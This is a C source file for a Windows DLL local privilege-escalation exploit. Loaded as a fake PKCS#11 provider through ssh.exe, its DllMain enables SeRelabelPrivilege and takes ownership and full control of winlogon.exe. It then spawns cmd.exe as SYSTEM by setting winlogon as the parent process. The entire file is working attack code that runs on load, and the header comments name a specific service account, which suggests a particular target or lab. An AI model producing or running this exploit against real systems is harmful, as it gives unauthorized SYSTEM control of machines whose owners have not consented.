/*
 * pkcs11-relabel-root.c
 *
 * SeRelabelPrivilege -> SYSTEM primitive.
 * Loaded as a fake PKCS#11 provider via:
 *   ssh.exe -I <this.dll> ... (ssh-pkcs11-helper.exe runs DllMain in the
 *   real svc_wic logon).
 *
 * 1. enable SeRelabelPrivilege
 * 2. open winlogon.exe with WRITE_OWNER
 * 3. set owner + mandatory label to current user
 * 4. reopen with WRITE_DAC, grant PROCESS_ALL_ACCESS
 * 5. reopen with PROCESS_CREATE_PROCESS
 * 6. CreateProcessW with PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = winlogon
 *    -> spawns C:\Windows\System32\cmd.exe as SYSTEM
 */

#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <aclapi.h>
#include <sddl.h>
#include <tlhelp32.h>
#include <stdlib.h>
#include <string.h>

#ifndef SE_RELABEL_NAME
#define SE_RELABEL_NAME "SeRelabelPrivilege"
#endif

#define CHILD_CMD "C:\\Windows\\System32\\cmd.exe"

static BOOL EnablePrivilege(HANDLE hToken, const char *name)
{
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (!LookupPrivilegeValueA(NULL, name, &luid))
        return FALSE;

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    if (!AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL))
        return FALSE;
    if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
        return FALSE;
    return TRUE;
}

static PSID GetCurrentUserSid(HANDLE hToken)
{
    DWORD len = 0;
    PTOKEN_USER tu = NULL;
    PSID sid = NULL;
    DWORD sidLen;

    GetTokenInformation(hToken, TokenUser, NULL, 0, &len);
    if (GetLastError() != ERROR_INSUFFICIENT_BUFFER)
        return NULL;

    tu = (PTOKEN_USER)malloc(len);
    if (!tu)
        return NULL;
    if (!GetTokenInformation(hToken, TokenUser, tu, len, &len)) {
        free(tu);
        return NULL;
    }

    sidLen = GetLengthSid(tu->User.Sid);
    sid = (PSID)malloc(sidLen);
    if (sid && !CopySid(sidLen, sid, tu->User.Sid)) {
        free(sid);
        sid = NULL;
    }
    free(tu);
    return sid;
}

static DWORD FindProcessByName(const char *name)
{
    HANDLE snap;
    PROCESSENTRY32 pe;
    DWORD pid = 0;

    snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE)
        return 0;

    pe.dwSize = sizeof(pe);
    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, name) == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

static BOOL TakeOwnership(DWORD pid, PSID sid)
{
    HANDLE hProc = OpenProcess(WRITE_OWNER, FALSE, pid);
    DWORD res;

    if (!hProc)
        return FALSE;

    res = SetSecurityInfo(hProc, SE_KERNEL_OBJECT,
                          OWNER_SECURITY_INFORMATION | LABEL_SECURITY_INFORMATION,
                          sid, NULL, NULL, NULL);
    CloseHandle(hProc);
    return res == ERROR_SUCCESS;
}

static BOOL GrantFullControl(DWORD pid, PSID sid)
{
    HANDLE hProc;
    PACL pOldDacl = NULL, pNewDacl = NULL;
    PSECURITY_DESCRIPTOR pSD = NULL;
    EXPLICIT_ACCESS ea;
    DWORD res;

    hProc = OpenProcess(WRITE_DAC | READ_CONTROL, FALSE, pid);
    if (!hProc)
        return FALSE;

    res = GetSecurityInfo(hProc, SE_KERNEL_OBJECT, DACL_SECURITY_INFORMATION,
                          NULL, NULL, &pOldDacl, NULL, &pSD);
    if (res != ERROR_SUCCESS) {
        CloseHandle(hProc);
        return FALSE;
    }

    ZeroMemory(&ea, sizeof(ea));
    ea.grfAccessPermissions = PROCESS_ALL_ACCESS;
    ea.grfAccessMode = GRANT_ACCESS;
    ea.grfInheritance = NO_INHERITANCE;
    ea.Trustee.TrusteeForm = TRUSTEE_IS_SID;
    ea.Trustee.TrusteeType = TRUSTEE_IS_USER;
    ea.Trustee.ptstrName = (LPTSTR)sid;

    res = SetEntriesInAclA(1, &ea, pOldDacl, &pNewDacl);
    if (res != ERROR_SUCCESS) {
        LocalFree(pSD);
        CloseHandle(hProc);
        return FALSE;
    }

    res = SetSecurityInfo(hProc, SE_KERNEL_OBJECT, DACL_SECURITY_INFORMATION,
                          NULL, NULL, pNewDacl, NULL);
    LocalFree(pSD);
    LocalFree(pNewDacl);
    CloseHandle(hProc);
    return res == ERROR_SUCCESS;
}

static BOOL SpawnChildWithParent(HANDLE hParent, const char *cmdline)
{
    STARTUPINFOEXA si;
    PROCESS_INFORMATION pi;
    SIZE_T attrSize = 0;
    BOOL ok;
    char cmd[MAX_PATH];

    if (strlen(cmdline) >= sizeof(cmd))
        return FALSE;
    strcpy(cmd, cmdline);

    ZeroMemory(&si, sizeof(si));
    si.StartupInfo.cb = sizeof(si);
    si.StartupInfo.dwFlags = STARTF_USESHOWWINDOW;
    si.StartupInfo.wShowWindow = SW_SHOW;

    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)
        HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, attrSize);
    if (!si.lpAttributeList)
        return FALSE;

    if (!InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize)) {
        HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
        return FALSE;
    }

    if (!UpdateProcThreadAttribute(si.lpAttributeList, 0,
                                   PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                                   &hParent, sizeof(hParent), NULL, NULL)) {
        DeleteProcThreadAttributeList(si.lpAttributeList);
        HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
        return FALSE;
    }

    ZeroMemory(&pi, sizeof(pi));
    ok = CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT | CREATE_NEW_CONSOLE,
                        NULL, NULL, &si.StartupInfo, &pi);
    if (ok) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }

    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    return ok;
}

static void RunExploit(void)
{
    HANDLE hToken = NULL;
    PSID sid = NULL;
    DWORD winlogon;
    HANDLE hParent;

    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken))
        return;

    sid = GetCurrentUserSid(hToken);
    if (!sid) {
        CloseHandle(hToken);
        return;
    }

    if (!EnablePrivilege(hToken, SE_RELABEL_NAME)) {
        free(sid);
        CloseHandle(hToken);
        return;
    }

    winlogon = FindProcessByName("winlogon.exe");
    if (!winlogon) {
        free(sid);
        CloseHandle(hToken);
        return;
    }

    if (!TakeOwnership(winlogon, sid)) {
        free(sid);
        CloseHandle(hToken);
        return;
    }

    if (!GrantFullControl(winlogon, sid)) {
        free(sid);
        CloseHandle(hToken);
        return;
    }

    hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, winlogon);
    if (!hParent) {
        free(sid);
        CloseHandle(hToken);
        return;
    }

    SpawnChildWithParent(hParent, CHILD_CMD);

    CloseHandle(hParent);
    free(sid);
    CloseHandle(hToken);
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved)
{
    (void)lpvReserved;
    if (fdwReason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hinstDLL);
        RunExploit();
    }
    return TRUE;
}
